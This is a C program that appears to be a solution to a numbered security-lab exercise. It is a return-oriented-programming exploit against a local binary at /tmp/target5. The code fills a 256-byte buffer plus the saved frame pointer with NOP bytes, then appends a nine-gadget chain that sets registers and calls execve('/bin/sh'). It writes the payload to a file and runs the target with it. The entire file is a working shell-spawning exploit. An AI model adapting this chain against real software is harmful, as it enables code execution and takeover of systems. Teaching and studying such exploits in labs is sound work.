#include <string.h>
#include <unistd.h>
#include "shellcode.h"
#include "write_xploit.h"

#define TARGET "/tmp/target5"
#define DEFAULT_OUTPUT "/tmp/xploit5_output"

int main(int argc, char *argv[])
{
  char exploit[256 + 8 + 9 * 8];  // buf + rbp + 9 gadgets
  // execve("/bin/sh", NULL, NULL);
  memset(exploit, 0x90, 256 + 8);
  memcpy(exploit + 256 + 8,
            (unsigned long long[]) {
                0x4042d6,  // pop rdi; ret;
                0x4d9000,  // "/bin/sh"
                0x4218b0,  // pop rsi; ret;
                0x0,       // NULL
                0x485d4b,  // pop rdx; ret;
                0x0,       // NULL
                0x472dff,  // pop rax; ret;
                59,        // execv
                0x48709c  // syscall; ret;
            },
        9 * 8);

  // Write the exploit buffer to a file
  write_xploit(exploit, sizeof(exploit), DEFAULT_OUTPUT);

  char *args[] = { TARGET, DEFAULT_OUTPUT, NULL };
  char *env[] = { NULL };
  execve(TARGET, args, env);
  perror("execve failed");

  return 0;
}